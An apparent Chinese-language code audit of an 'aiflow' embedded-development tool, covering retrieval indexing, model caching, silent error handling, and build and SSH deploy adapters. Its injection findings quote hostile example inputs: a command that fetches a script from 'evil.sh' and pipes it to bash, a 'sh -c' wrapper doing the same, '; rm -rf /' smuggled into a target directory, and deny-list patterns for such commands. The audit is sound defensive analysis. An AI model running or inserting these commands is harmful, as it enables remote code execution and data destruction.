### 新增 R5-7：`analyze.py` 的 `_extract_c` 使用正则提取函数，**无法处理跨行函数声明**（已知缺口），且 `_C_FUNC_RE` 可能误匹配 `if (...)` 等控制语句

`_C_FUNC_RE`：
```python
r"^(?:[A-Za-z_][\w\s\*&:<>,]*?)\b([A-Za-z_]\w*)\s*\([^;{}]*\)\s*"
r"(?:const\s*)?(?::[^{;]*)?\s*\{"
```

这个正则要求 `{` 与函数签名**在同一行**（`\s*` 不匹配换行，除非用了 `re.S`，但这里没有）。C/C++ 中常见的函数定义是：
```c
int
foo(int x)
{
    ...
}
```
或
```c
int foo(
    int x
) {
```
这些**不会被匹配**。`PROGRESS.md` 已承认“跨行 C/C++ 函数声明未索引”，但这是**符号索引的核心能力**，缺失意味着 `retrieve_context` 的符号命中会遗漏大量真实函数。

同时，`_C_FUNC_RE` 的 `[^;{}]*` 在参数列表内不匹配 `{}`，但 C++ 的 lambda 或初始化列表可能包含 `{}`，导致误匹配或漏匹配。`_C_KEYWORDS` 过滤了 `if`/`for`/`while`，但 `do {`、`switch {` 等可能漏网。

**严重度：中。** 这是 `analyze.py` docstring 中“正则近似（阶段 9 够用，精确解析留阶段 10 评估 ctags/tree-sitter）”的已知妥协，但需要明确：**在 tree-sitter 接入之前，符号索引的召回率是有上限的**，`retrieve_context` 的兜底（源码行匹配 + RAG）需要承担更大的责任。当前 R5-4 的固定分块又削弱了 RAG 的质量，两者叠加意味着“检索”这一层整体上是脆弱的。

### 新增 R5-8：`retriever.search_code` 的 snippet 截断逻辑是**不一致的**——`if len > 800: content[:800] + "..."` 的 `else` 分支是 `content[:300] + ...`，导致短内容被截得更短

```python
"snippet": r["content"][:800] + "..." if len(r["content"]) > 800 else r["content"][:300] + ("..." if len(r["content"]) > 300 else "")
```

如果 `content` 长度是 400：`len > 800` 为 False，走 `else`，`content[:300] + "..."`，**400 字符的内容被截成 300 字符**。如果 `content` 长度是 200：`content[:300] + ""`，完整返回。逻辑是“长内容截到 800，短内容截到 300”，但 301–800 字符的内容会被**不必要地截断**。这可能是一个复制粘贴错误或意图不明确（“短内容也应该限制在 300？”），但当前实现是**信息损失**——500 字符的有用片段被截成 300，而 `propose_fix` 依赖这些片段来生成 patch。

**严重度：低。** 修复方向：统一为 `content[:800] + ("..." if len > 800 else "")`，或者明确文档化“snippet 上限 800，短内容不截断”。

### 新增 R5-9：`indexer.build_datasheet_index` 使用 `pymupdf` 的 `get_text("text")` 提取 PDF 文本，**没有处理扫描版 PDF（图片型 PDF）**，也没有处理表格和寄存器映射表

`page.get_text("text")` 对**文本型 PDF** 有效，但对**扫描版 PDF**（图片）返回空字符串。芯片手册（datasheet）经常是扫描版或混合版，寄存器映射表可能是图片。当前代码在 `if not text: continue` 处跳过空白页，**不会尝试 OCR**，也不会警告用户“此 PDF 无可提取文本”。用户运行 `rag index-datasheet` 后得到 `chunks_indexed: 0`，但不知道为什么。

**严重度：中。** 对于“芯片手册解析”这个 aiflow 的核心能力（`VISION.md` 明确列为 C 类故障的应对手段），对扫描版 PDF 的沉默失败是一个**产品级可用性缺陷**。修复方向：检测“连续多页无文本”时，在返回的 `data` 中附加 `warnings: ["PDF 可能为扫描版，建议使用 OCR 预处理"]`，或集成 `pymupdf` 的 `get_text("dict")` + OCR 可选路径。

---

## 【最新结论】

### 结论 R（高）：`embedder.get_model()` 无进程内缓存，每次 `embed_texts` 都重新加载 ~2GB 模型——索引构建和检索的性能杀手

`get_model()` 返回 `SentenceTransformer(...)`，没有任何 `_MODEL_CACHE` 或 `lru_cache`。`indexer.build_index` 在批次循环中调用 `embed_texts`，每次触发完整模型加载。bge-m3 在 CPU 上约 1–2 GB RAM，加载时间秒级到十秒级。**严重度：高。** 这是最简单的修复（模块级缓存），但影响巨大。外部参考 5 明确指出“in-process loads one model copy per process”是标准模式，`m3-memory` 等项目甚至用共享 server 来避免多进程重复加载。

### 结论 S（高）：RAG fallback 链路上的 `except Exception: pass` 使 `retrieve_context` 的语义兜底可以静默失效

`retrieve.py` 的 RAG fallback 被 `except Exception: pass` 包裹，`search_code` 的 `ok=False` 和 `errors` 被完全忽略。如果 LanceDB 不可用、模型加载失败、DB 损坏，`retrieve_context` 会返回一个**空 results 的成功响应**，CC 无法区分“真的没找到”和“RAG 层崩溃了”。**严重度：高。** 这是 `CONVERSATION_RULES.md` R29“严禁吞错”的直接违反，且位于认知层核心链路。

### 结论 T（高）：固定 50 行分块与“语义检索/Graph RAG”的承诺严重脱节，tree-sitter 依赖已声明但未使用

`_chunk_code_file` 按 50 行切分，函数和类被拦腰截断。`pyproject.toml` 已包含 `tree-sitter` 依赖，但 `indexer.py` 的 docstring 承认“后续可替换”。外部参考 4 的实证：AST-based chunking 在代码检索的答案正确性上比固定窗口高 9–11 个百分点，且“never lets the chunker break the unit the query is asking for”。**严重度：高（对核心承诺的偏离）。** 这是 `ARCHITECTURE.md` §1.2 明确承诺的能力，当前实现是“声明了但没兑现”。

### 结论 U（中高）：`_get_api_key` 跨供应商复用 `ANTHROPIC_AUTH_TOKEN` 作为 DeepSeek Key，配置冲突时静默失败

`or` 短路优先返回 `ANTHROPIC_AUTH_TOKEN`，用 Claude 的 token 调用 DeepSeek API，401 错误被 `except Exception` 捕获并返回模糊的 `API call failed`。**严重度：中高。** 在同时使用 Claude 和 DeepSeek 的开发机上几乎必然触发。修复方向：只读 `DEEPSEEK_API_KEY`，不跨供应商复用 token。

### 结论 V（中高）：LanceDB 的 `drop_table + create_table` 是全量重建，与“增量索引”承诺矛盾，且存在崩溃窗口的数据丢失风险

每次 `rag index` 删除整个表并重建。外部参考 6/7 指出 LanceDB 支持 `optimize()` 增量索引和 `merge_insert` upsert，且使用排他文件锁（多进程并发写会失败）。`drop_table` 成功后崩溃会导致索引空状态。**严重度：中高。** 修复方向：用增量 upsert 或“临时表 + 原子重命名”替代直接 drop。

### 结论 W（中）：`classify_symptom` 无 schema 校验、无重试修复，`evidence.py` 的标签名称硬编码与 prompt 枚举无契约绑定

LLM 输出的 `tags` 可能是非法枚举值或遗漏关键标签，`evidence.select_evidence` 在 `tags` 非空时完全信任 LLM，不启用词表兜底。标签字符串（`mcu_dead` 等）在 `evidence.py` 中硬编码，与 `classify_symptom` 的 prompt 没有契约测试。**严重度：中。** 这直接关系到结论 R1-6（语义分类评估基准缺失）。

---

## 【外部参考】

**【外部参考 19｜LLM 结构化输出的 validate-repair-retry 模式】**
业界标准做法是“validate, repair, retry”：首次 JSON 解析失败时，将 `JSONDecodeError` 的文本附在重试 prompt 中，让模型修正，而不是直接放弃。`rag-architectures` 的 `StructuredCaller` 实现是“on failure re-prompts once with the parse error attached — the cheapest reliable repair loop”。`parsec-llm` 和 `outputguard` 提供了完整的 enforcement engine 和 15 种修复策略。LangChain 的 `RetryOutputParser` 设置 `max_retries=2~3` 是常见默认。**与本项目比对**：`classify_symptom` 和 `analyze_crash_logs` 都是一次失败即放弃，没有 repair loop。对于 `classify_symptom` 这种输出极短（`max_tokens=200`）的调用，重试成本极低，收益明确。

**【外部参考 20｜Embedding 模型的进程内单例与共享服务】**
`m3-memory` 项目指出：“in-process loads one model copy per process, and a typical setup runs several (MCP server, cognitive loop, CLI), while the shared server keeps one model in RAM for all of them.” `kb-memory` 实现“延迟加载 + 首次 embed 才加载模型”。`sshipanoo` 的博客给出 `cls._shared_model = SentenceTransformer(...)` 的类变量单例模式。**与本项目比对**：aiflow 的 `get_model()` 每次调用都 `return SentenceTransformer(...)`，没有缓存。考虑到 aiflow 的部署形态（CLI + MCP server + daemon 可能同时运行），**每个进程都会加载自己的模型副本**，内存峰值是 `进程数 × 2GB`。最小修复是模块级缓存；更完整的方案是考虑与 aiflow 已有的 daemon 架构结合，让 daemon 持有一个共享的 embed 服务。

**【外部参考 21｜LanceDB 的排他文件锁与增量索引最佳实践】**
LanceDB Embedded 使用**排他性文件锁**，“only one process can access the database at a time”。`optimize()` 用于增量索引更新，`merge_insert` 用于 upsert（但 LanceDB “has no native upsert”，需要“delete by id then re-add”）。最佳实践：“run optimize() after large writes or on a schedule”，以及“Rebuild the index after bulk writes that increase row count by more than 20%”。**与本项目比对**：`indexer.build_index` 的 `drop_table + create_table` 绕过了所有这些机制，且**没有处理文件锁冲突**——如果 daemon 或另一个索引进程正在写，`drop_table` 会失败或挂起。`retriever.search_code` 直接 `lancedb.connect` + `open_table`，也没有处理“DB 正在被写”的一致性问题（外部参考 7：“a table handle sees its own committed writes... does not automatically check for changes made through other handles”）。

**【外部参考 22｜审计脱敏的“记录命中但不记录值”原则】**
阿里云可观测的脱敏审计实践：“每次命中规则都会被记录（规则名称和命中次数——绝不会记录值本身）”。Overleaf 的日志策略：“never log full secret material... Mask by default”。`cloakllm` 强调“tamper-evident audit logs”。**与本项目比对**：`redact.py` 的 `hits` 列表记录了 `alias:MyAPIKey` 和 `private_ip:...`，这是**记录值本身**（`private_ip:192.168.1.1` 包含了原始 IP 字符串），违反了“不记录值”的原则。同时，R4-5 指出的“alias 替换掩盖密钥存在”在外部参考 22 的框架下是**审计完整性缺陷**——`hits` 应该包含 `openai_key` 的命中标记，即使文本已被 alias 替换。

**【外部参考 23｜扫描版 PDF 的 RAG 预处理】**
芯片手册常为扫描版或混合版，`pymupdf.get_text("text")` 对图片型页面返回空。业界做法是“检测连续多页无文本 → 提示 OCR 预处理”或使用 `get_text("dict")` + Tesseract/OCRmyPDF 管道。**与本项目比对**：`build_datasheet_index` 在 `if not text: continue` 处静默跳过，没有警告用户“此 PDF 可能无法被检索”。对于“芯片手册解析”这一 aiflow 核心能力，沉默失败是产品级缺陷。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R1-6（语义分类评估） | **证实 + 升级为结论 W** | `classify_symptom` 无重试、无 schema 校验；`evidence.py` 标签硬编码无契约 |
| R1-5（workspace hash） | **部分修正** | `prof.name` 作为 LanceDB 目录名，同名项目串数据；路径安全未校验 |
| R3-6（token_used 空壳） | **找到数据源** | `llm.py` 返回 `tokens_used`，但节点层未通过 `token_used_delta` 累加 |
| R2-2（--db 默认值） | 本轮未触及 | — |
| R5-1（API Key 跨供应商） | **新增，结论 U** | `_get_api_key` 的 `ANTHROPIC_AUTH_TOKEN or DEEPSEEK_API_KEY` |
| R5-2（embedder 无缓存） | **新增，结论 R** | `get_model()` 每次 `return SentenceTransformer(...)` |
| R5-3（RAG fallback 吞异常） | **新增，结论 S** | `retrieve.py` `except Exception: pass` |
| R5-4（固定 50 行分块） | **新增，结论 T** | `_chunk_code_file` 50 行切分；tree-sitter 依赖未用 |
| R5-5（LanceDB 全量重建） | **新增，结论 V** | `drop_table + create_table`；无锁冲突处理 |
| R5-6（tags 二元信任） | **新增，结论 W 的一部分** | `if tags: return cond_tag in tags`，词表闭嘴 |
| R5-7（C 函数正则局限） | 新增，已知缺口 | `_C_FUNC_RE` 不跨行；`PROGRESS.md` 已承认 |
| R5-8（snippet 截断不一致） | 新增，低 | `retriever.search_code` 的 `else content[:300]` |
| R5-9（扫描版 PDF 沉默） | 新增，中 | `get_text("text")` 空则 `continue`，无警告 |

> **下轮优先请求**：`aiflow/nodes/` 目录（`classify_symptom` 节点、`apply_patch` 节点、`verify` 节点）、`aiflow/tools/deploy.py`、`aiflow/tools/debug_jlink.py`、`aiflow/tools/ssh.py`（验证 `scp_put` 的源路径校验）。如果 `nodes/` 文件多，优先 `classify_symptom` 节点及其测试、`apply_patch` 节点。


---

# Round 6｜审计批次：构建与部署适配器层（build / build_keil / build_qmake / build_ninja / deploy / deploy_keil / deploy_ssh）

## 【文件列表】
- `aiflow/tools/build.py`（BuildAdapter 基类 + cmake adapter + registry 派发）
- `aiflow/tools/build_keil.py`（Keil UV4 build adapter）
- `aiflow/tools/build_qmake.py`（qmake shadow build adapter）
- `aiflow/tools/build_ninja.py`（ninja adapter，扩展性验收）
- `aiflow/tools/deploy.py`（DeployAdapter 基类 + registry 派发）
- `aiflow/tools/deploy_keil.py`（Keil UV4 flash adapter）
- `aiflow/tools/deploy_ssh.py`（SSH scp 部署 + 可选 restart）

> 本批是执行层的核心。分层架构方向正确，但适配器契约存在多处隐式假设，`deploy_ssh` 的原子性缺口是本轮最高严重度发现。

---

## 【认知更新】

### 更新 R3-1（`_apply_retry` 回滚只覆盖 apply_patch）：**`deploy` 的副作用在适配器层没有任何补偿/幂等声明，`_apply_retry` 的缺口在 deploy 路径上完全暴露**

`deploy_keil.deploy` 和 `deploy_ssh.deploy` 的签名都有 `rebuild: bool`，`deploy_keil` 在 `rebuild=True` 时**先调 `KeilAdapter().build(profile)`，成功后才 flash**。这意味着 `deploy` 节点是一个**复合副作用**：build 的产物（`.axf`）被更新，然后 flash 的副作用（目标板固件被改写）发生。`runner._apply_retry` 在回退到 `deploy` 之前时，**不会撤销任何 deploy 的副作用**——目标板停留在上一次 flash 的固件，而源码可能已经回退到更早的 patch 之前。如果后续重新 `build` 失败，目标板会与源码不一致，`verify` 基于错误的硬件状态运行。

**严重度：高（维持 R3-1 的评级，且在 deploy 路径上得到证实）。** 修复方向：节点应声明 `_side_effects: ["target_device"]`，runner 在回退时至少记录“目标板可能处于不一致状态”，或 `verify` 节点在开始前检查 deploy 的 `completed_at` 与当前源码的 fingerprint 是否匹配。

### 更新 R5-5（LanceDB 全量重建）：**同样的“非原子替换”模式在 `deploy_ssh` 中重现——scp 直接写入目标路径，没有临时文件 + rename**

`deploy_ssh.deploy` 的 scp 步骤：
```python
remote_dst = f"{remote}:{target_dir.rstrip('/')}/"
scp_argv = ["scp", "-P", str(port), str(local_artifact), remote_dst]
p = subprocess.run(scp_argv, ...)
```

**scp 直接写到最终文件名**。外部参考 7（homeboy issue #14861）记录了这个模式的真实后果：“scp: ...: Text file busy when updating an in-use binary”——如果目标板上的进程正在运行该二进制，scp 会因文件被占用而失败；更隐蔽的是，即使 scp 成功，**写入过程中目标文件处于“部分旧、部分新”的状态**，如果此时有服务启动或 watchdog 重启，会加载一个损坏的二进制。外部参考 3 的标准修复是“上传到临时文件 + 同目录原子 rename”：“atomic.upload_file deliberately uploads beside the destination and renames into place... Upload to a temporary file in the same directory and atomically replace the destination.”对于运行中进程的场景，还需要先停止服务、上传、rename、再启动（或使用 `--delay-updates` 的 rsync）。

**严重度：高。** 这是执行层最直接的“副作用原子性”缺陷，与结论 F（durable execution 的副作用幂等）同源，但影响更即时：一次部署失败或中途中断，目标板可能留下一个不可启动的二进制。

### 更新 R2-1（MCP 签名不匹配）：**`deploy` 的 MCP 签名 `deploy(profile, rebuild=True, timeout=600)` 没有 `artifact` 参数，但 `SshDeployAdapter.deploy` 有 `artifact`——MCP 层无法传递显式 artifact**

`mcp_server.py` 中 `deploy` 的签名是 `def deploy(profile: str, rebuild: bool = True, timeout: int = 600) -> dict`，没有 `artifact`。但 `DeployAdapter.deploy` 和 `SshDeployAdapter.deploy` 都接受 `artifact: str | None = None`，`deploy_ssh` 的逻辑是“rebuild=False 时，如果 `artifact` 参数非空，用它作为部署源”。**CC 通过 MCP 调用 `deploy` 时，无法传递 `artifact`**，只能依赖 `profile.deploy.local_artifact` 或 build adapter 返回的 artifact。对于“只 flash 现有二进制、不重新 build”的场景（`rebuild=False`），如果 build adapter 不返回 artifact（如 KeilAdapter 返回的 data 中有 `axf` 但 `deploy_ssh` 不读它），用户必须修改 profile，而不是在调用时指定。

**严重度：中。** 修复方向：在 `mcp_server.deploy` 签名中增加 `artifact: str | None = None` 并传递给 adapter；或者在 `DeployAdapter` 契约中明确“artifact 仅在 rebuild=False 时生效”，并在 MCP 层暴露。

### 新增 R6-1：适配器契约的 `tool_name` 混叠——adapter 内部返回自己的 `tool_name`，`build()`/`deploy()` 派发器**强制覆盖**，但 adapter 的 `raw_tail`/`errors` 仍然指向 adapter 名

`build.build()`：
```python
result = instance.build(prof, timeout=timeout)
...
if result.tool_name != tool_name:
    result.tool_name = tool_name  # 覆盖为 "build"
```

`CMakeAdapter.build` 返回 `tool_name = "build_cmake"`，`KeilAdapter.build` 返回 `"build_keil"`，派发器统一覆盖为 `"build"`。**这本身是合理的**（对外统一工具名），但 `result.raw_tail` 和 `result.errors` 中的 `location`（如果有）仍然可能引用 adapter 内部名称，而 `result.data` 中的 `"adapter": "cmake"` / `"adapter": "keil"` 是区分的。问题在于：**`tool_name` 被覆盖后，adapter 内部的错误信息（如 `"build_cmake: no build steps"`）与 `tool_name="build"` 不一致**，下游 `summary.py` 或用户看到的错误可能指向一个“不存在的工具”。这不是立即的 bug，而是契约一致性的缺口。

**严重度：低。** 修复方向：adapter 内部应返回 `tool_name="build"`（或由派发器在调用前注入），adapter 名只通过 `data["adapter"]` 区分。

### 新增 R6-2：`CMakeAdapter` 的 `shell=True` 路径——`profile.build.command` 是**用户可控的字符串**，虽然有 policy 检查，但 policy 的 `_DANGEROUS_PATTERNS` 覆盖范围有限

`CMakeAdapter.build`：
```python
if profile.build.command:
    ctx = policy.ActionContext(action="build", command=profile.build.command)
    decision = policy.check(ctx)
    if decision.action == "deny":
        return make_denied(...)
...
p = subprocess.run(profile.build.command, shell=True, ...)
```

`policy._DANGEROUS_PATTERNS` 拦截了 `curl|bash`、`rm -rf /`、`dd of=/dev/sd*` 等，但**没有拦截 `;`、`&&`、`|` 等命令分隔符**。如果 `profile.build.command` 是 `cmake --build build && curl evil.sh | bash`，policy 的 `shell_pipe_exec` 正则 `\b(curl|wget)\b[^|;]*\|\s*(bash|sh|zsh)\b` 会命中 `curl evil.sh | bash`，**但 `&&` 前面的部分不会被拦截**。更一般地，任何“静态可信命令 + 注入”的组合，只要注入部分不匹配已知危险模式，就会通过 policy。外部参考 4/8/12 的一致结论是：**`shell=True` + 用户可控输入 = 命令注入**，应“never use shell=True with user input”，或使用列表参数 + `shlex.quote`。[reference:1]

**严重度：中高。** `profile.build.command` 虽然是“用户自己写的配置”，但 aiflow 的安全模型承诺“危险动作永远 deny”，而当前 policy 是**黑名单模式**，无法覆盖所有注入向量。修复方向：对 `shell=True` 路径，要么强制使用 `argv` 列表（`steps` 分支已经是列表，是安全的），要么在 policy 中增加“检测 `;`/`&&`/`|`/`$()` 并 deny”的规则，或使用 `shlex.split` + `shell=False`（但这会改变 `command` 的语义，需要文档化）。

### 新增 R6-3：`KeilAdapter` 的“成功判定”依赖 `axf mtime` + 日志 `0 Error(s)`，但 `axf_updated` 为空时 `success = has_zero_errors and returncode == 0`——**增量构建（无 .axf 更新）会被误判为成功，即使实际编译失败**

`KeilAdapter.build`：
```python
success = has_zero_errors and (bool(axf_updated) or returncode == 0)
```

如果是一次**无源码变更的增量构建**，`.axf` 的 mtime 不会更新，`axf_updated` 为空列表，`bool(axf_updated)` 为 False。此时 `success` 退化为 `has_zero_errors and returncode == 0`。如果 UV4.exe 在“没有需要编译的文件”时返回 0，且日志中包含 `0 Error(s)`，`success` 为 True——这是正确的（没有错误）。但如果 UV4.exe 因为**工程配置错误**（如目标不存在、工具链路径错误）而**没有实际编译**，却碰巧返回 0 且日志中残留上一次的 `0 Error(s)`，`success` 会被误判为 True。`_ZERO_ERRORS_RE` 只检查日志文本，**不验证日志是否是本次构建新生成的**。如果 `log_path` 在构建前已存在且未被覆盖（UV4 可能追加而不是覆盖），`has_zero_errors` 会读取到**旧日志**的 `0 Error(s)`，与本次构建无关。

**严重度：中高。** 外部参考 6 的教训与此同源：mtime 是脆弱的信号，需要“content digest + mtime 单调性”的组合来保证正确性。修复方向：在构建前**删除或重命名旧日志**，构建后检查日志的 mtime 是否更新；`axf_updated` 为空时，不应无条件信任 `returncode==0`，而应至少检查日志文件中是否有“本次构建”的标记（如 `Rebuild target` 或时间戳）。

### 新增 R6-4：`KeilAdapter._invoke_uv4` 和 `KeilDeployAdapter._invoke_uv4_flash` 使用 `-j0` 参数，但 `-j0` 的语义是“不使用多核并行”，在大型工程中会**显著拖慢构建**，且 `-j0` 与 `-jN` 的行为差异未被文档化

`argv = [str(uv4), "-b", str(project), "-t", target, "-j0", "-o", str(log_path)]`

Keil UV4 的 `-j0` 表示“禁用多核编译”，`-jN`（N>0）启用 N 核并行。对于嵌入式工程（尤其是 STM32 级别的大工程），单核构建可能比多核慢数倍。`build.py` 的 docstring 没有解释为什么选择 `-j0`（可能是为了构建日志的可读性或避免 UV4 的并行 bug），但这是一个**未文档化的性能妥协**。

**严重度：低。** 修复方向：在 docstring 中说明 `-j0` 的原因（如果是为了稳定性），或将其作为 `profile.build.keil.jobs` 可配置项，默认 `-j0` 但允许用户覆盖。

### 新增 R6-5：`build_qmake` 的 `_find_pro` 在多个 `.pro` 文件时“取第一个排序结果”，并附加 `note`，但**不询问用户**，也不验证该 `.pro` 是否是真正的项目入口

```python
pros = sorted(profile.root.glob("*.pro"))
if len(pros) > 1:
    note = f"multiple .pro files, using first: {pros[0].name} ..."
```

如果一个 Qt 项目根目录有 `app.pro` 和 `tests.pro`，`sorted` 会选 `app.pro`（按字母序），但如果真正的入口是 `dashboard.pro`，`app.pro` 可能是一个子模块。**取第一个是静默的猜测**，构建可能成功（编译了错误的模块），但产物不是用户想要的。`build_qmake` 没有 gate，也没有让 CC 在 `note` 非空时询问用户。

**严重度：中。** 修复方向：当 `len(pros) > 1` 且 `profile.build.pro_file` 未指定时，返回 `make_failure` 并列出所有候选，要求用户显式配置，而不是静默选第一个。

### 新增 R6-6：`SshDeployAdapter` 的 `mkdir -p {target_dir}` 和 `restart_cmd` 通过 `ssh remote command` 传递——**`target_dir` 和 `restart_cmd` 是用户可控字符串，存在远程命令注入风险**

```python
mkdir_argv = ["ssh", "-p", str(port), remote, f"mkdir -p {target_dir}"]
...
p = subprocess.run(["ssh", "-p", str(port), remote, restart_cmd], ...)
```

`ssh` 的最后一个参数是**远程 shell 执行的命令字符串**，不是 argv 列表。如果 `target_dir` 包含 `; rm -rf /` 或 `$(...)`，远程 shell 会执行它。`restart_cmd` 同理。`policy.check` 对 `restart_cmd` 有 `scan_dangerous_patterns`，但**`target_dir` 没有经过 policy 检查**。`scp` 的 `remote_dst` 也包含 `target_dir`，同样没有经过 shell 转义。

**严重度：中高。** 这是 SSH 部署的经典注入面。外部参考 4/8/12 指出 `shell=True` 和字符串拼接是注入根因。[reference:4]修复方向：对 `target_dir` 做 `shlex.quote` 后再拼入远程命令；或者使用 SFTP（`paramiko`）的 `mkdir`/`put` API，避免经过远程 shell。`restart_cmd` 虽然经过 policy，但仍应 `shlex.quote` 整个命令，或使用 `ssh remote -- <argv>` 的形式（OpenSSH 支持将远程命令作为独立 argv 传递，但需要服务端支持）。

### 新增 R6-7：`deploy_keil` 的 `artifact` 参数被**显式忽略**，docstring 说“keil 烧写用 build.keil 配置的工程，不需要它”——但这意味着 `deploy` 的 `artifact` 契约是**不一致的**：ssh adapter 用 artifact，keil adapter 不用

`KeilDeployAdapter.deploy` 的签名接受 `artifact`，但注释明确说“artifact 参数为统一接口而存在；keil 烧写用 build.keil 配置的工程，不需要它”。`SshDeployAdapter.deploy` 则**依赖 artifact**（rebuild=False 时从 `artifact` 参数或 `local_artifact` 配置读取）。这意味着 `DeployAdapter` 基类的 `artifact` 参数在**不同实现中有不同的语义**——对 ssh 是“部署源”，对 keil 是“被忽略”。如果 CC 或用户按“统一接口”的假设传 `artifact`，在 keil 下会静默无效果。

**严重度：中。** 修复方向：要么将 `artifact` 从基类中移除（ssh 用 `profile.deploy.local_artifact`），要么在基类 docstring 中明确“artifact 仅在某些 adapter 中生效”，并让 keil adapter 返回 `warnings: ["artifact ignored for keil adapter"]` 而不是静默忽略。

### 新增 R6-8：`build_ninja` 的“纯新增文件不改核心”是**真实的扩展性成果**，但 `_ensure_adapter_loaded` 的 `except ModuleNotFoundError: pass` 会**吞掉 adapter 文件内部的 ImportError**，导致“adapter 存在但加载失败”被误报为“adapter 不存在”

```python
def _ensure_adapter_loaded(adapter_name: str) -> None:
    try:
        importlib.import_module(f"aiflow.tools.build_{adapter_name}")
    except ModuleNotFoundError:
        pass
```

如果 `build_keil.py` 内部 `from aiflow.tools.build import BuildAdapter` 失败（循环导入、依赖缺失），`ModuleNotFoundError` 会被 `pass` 吞掉，然后 `registry.resolve_adapter("build", "keil")` 会抛 `AdapterNotFoundError`，错误信息是“adapter not found”，而不是“adapter 加载时 ImportError”。这会浪费排查时间。

**严重度：低。** 修复方向：`except ModuleNotFoundError` 只应在 `e.name == f"aiflow.tools.build_{adapter_name}"` 时静默（即 adapter 文件不存在），其他 `ModuleNotFoundError` 应重新抛出或记录 warning。

### 新增 R6-9：`CMakeAdapter` 的 `steps` 分支没有超时隔离——每个 `subprocess.run` 有 `timeout`，但**多个 step 之间没有累计超时**，且 `steps` 中的 `argv` 是**用户可控列表**，如果 `argv` 包含 `;` 或 `|`，`subprocess.run(argv)` 不会经过 shell（安全），但如果 `argv` 的第一个元素是 shell 脚本，仍然会执行

`steps` 分支使用 `subprocess.run(argv, ..., shell=False)`（默认），是安全的。但如果用户配置 `argv: ["sh", "-c", "make && curl evil.sh | bash"]`，`sh -c` 会执行 shell 命令。**`argv` 的“列表”形式并不保证安全**，因为列表可以合法地包含 `sh`/`bash`/`cmd`/`powershell` 作为第一个元素。

**严重度：中。** 修复方向：policy 应检查 `argv[0]` 是否是已知的 shell 解释器，如果是，则对后续参数执行 `scan_dangerous_patterns`；或者文档化“argv 必须是可执行文件 + 参数，不允许 shell 包装”。

---

## 【最新结论】

### 结论 X（高）：`deploy_ssh` 的 SCP 直接写入最终路径，**非原子部署**会在运行中进程更新时导致“Text file busy”或“部分写入二进制被加载”

这是本轮最高严重度的发现。`scp` 直接 `remote:target_dir/`，没有临时文件 + rename。外部参考 7 的 homeboy issue #14861 记录了真实生产事故：“scp: ...: Text file busy when updating an in-use binary”——目标板进程正在运行该文件时 scp 失败；即使 scp 成功，写入过程中的部分状态也可能被服务启动或 watchdog 捕获，导致加载损坏的二进制。标准修复是“上传到同目录临时文件 + 原子 `mv`”，对于运行中进程还需要先停止服务（或使用 `rsync --delay-updates`）。**严重度：高。** 这是执行层“副作用原子性”的最直接缺口，与结论 F 同源但影响更即时。

### 结论 Y（中高）：`CMakeAdapter` 的 `shell=True` + `profile.build.command` 是命令注入面，policy 黑名单无法覆盖 `;`/`&&`/`$()` 等分隔符

`profile.build.command` 通过 `shell=True` 执行，policy 的 `_DANGEROUS_PATTERNS` 只拦截已知危险模式，不拦截命令分隔符和注入向量。外部参考 8/12 的一致结论是“`shell=True` + 用户可控输入 = 命令注入”，应使用列表参数或 `shlex.quote`。[reference:6]**严重度：中高。** 虽然 `profile` 是用户自己的配置，但 aiflow 的安全模型承诺“危险动作永远 deny”，黑名单无法兑现这个承诺。

### 结论 Z（中高）：`KeilAdapter` 的成功判定依赖 `axf mtime` + 日志 `0 Error(s)`，增量构建和旧日志残留会导致误判

`success = has_zero_errors and (bool(axf_updated) or returncode == 0)` 在增量构建（`axf_updated` 为空）时退化为信任 `returncode` 和日志文本，而日志可能来自上一次构建。外部参考 6 的教训：mtime 是脆弱信号，需要“content digest + mtime 单调性”的组合。**严重度：中高。** 构建成功误报的代价是后续 deploy 烧写一个实际上没有更新（或编译失败）的固件，`verify` 基于错误前提运行。

### 结论 AA（中高）：`SshDeployAdapter` 的 `target_dir` 未经过 shell 转义就拼入远程命令（`mkdir -p {target_dir}`、`scp remote:target_dir/`），存在远程命令注入风险

`ssh` 的远程命令参数和 `scp` 的 remote 路径都是**字符串拼接**，`target_dir` 中的 `;`、`$()`、空格等会改变远程 shell 的解析。`restart_cmd` 虽然经过 policy，但仍应 `shlex.quote`。**严重度：中高。** 修复方向：对 `target_dir` 和 `restart_cmd` 使用 `shlex.quote`，或切换到 SFTP 的 `mkdir`/`put` API（不经过远程 shell）。

### 结论 AB（中）：适配器契约的 `artifact` 语义不一致——ssh adapter 依赖，keil adapter 忽略，MCP 层无法传递

`DeployAdapter` 基类有 `artifact` 参数，`SshDeployAdapter` 使用它，`KeilDeployAdapter` 显式忽略，`mcp_server.deploy` 不暴露它。这是一个**契约的局部实现**，用户无法通过统一接口可靠地指定部署源。**严重度：中。**

### 结论 AC（中）：`build_qmake` 在多个 `.pro` 文件时静默选第一个，没有 gate 或失败

`sorted(glob("*.pro"))[0]` 是猜测，可能编译错误的模块。**严重度：中。** 修复方向：多个 `.pro` 时返回 `make_failure` 并要求显式配置。

---

## 【外部参考】

**【外部参考 24｜SCP 不支持 rename，原子上传必须用临时文件 + `mv` 或 SFTP rename】**
StackOverflow 和 Progress 文档明确指出：“SCP protocol does not support file rename... Upload explicitly to a temporary file name and rename afterwards”[reference:10]。`homeboy` 的生产事故记录：“scp: ...: Text file busy when updating an in-use binary”。`sshw` 的 `--atomic` 实现：“writes a temporary file in the destination directory, verifies its size and closes it before replacing the destination using posix-rename”[reference:12]。**与本项目比对**：`deploy_ssh` 直接 scp 到最终路径，没有临时文件 + rename，也没有先停止服务。修复方向：scp 到 `target_dir/.aiflow-upload-<pid>.tmp`，然后 `ssh remote mv -f <tmp> <final>`；如果 `restart_cmd` 存在，应先停止服务、再 rename、再启动。

**【外部参考 25｜Keil UV4 的命令行模式会启动 GUI 应用，日志不 pipe 到 stdout，退出码不可靠】**
CMake 的 uVision Generator 草案指出：“uVision does not pipe the build log to StdOut (because even when calling it from the command line, they start a gui application)”。Keil 命令行实践显示 `UV4.exe -b -j0 Project.uvprojx -o build_log.txt` 是常见用法，但“这个命令是敲进去就执行完的”，退出码和日志的可靠性需要额外验证[reference:14]。**与本项目比对**：`KeilAdapter` 已经意识到 `returncode` 不可靠，使用 `axf mtime` + `0 Error(s)` 做交叉验证，这是正确的方向。但 `axf mtime` 的增量构建误判和旧日志残留需要额外防护。建议在构建前删除或重命名旧日志，构建后检查日志 mtime。

**【外部参考 26｜mtime 作为构建信号是脆弱的，需要 content digest + 单调性保证】**
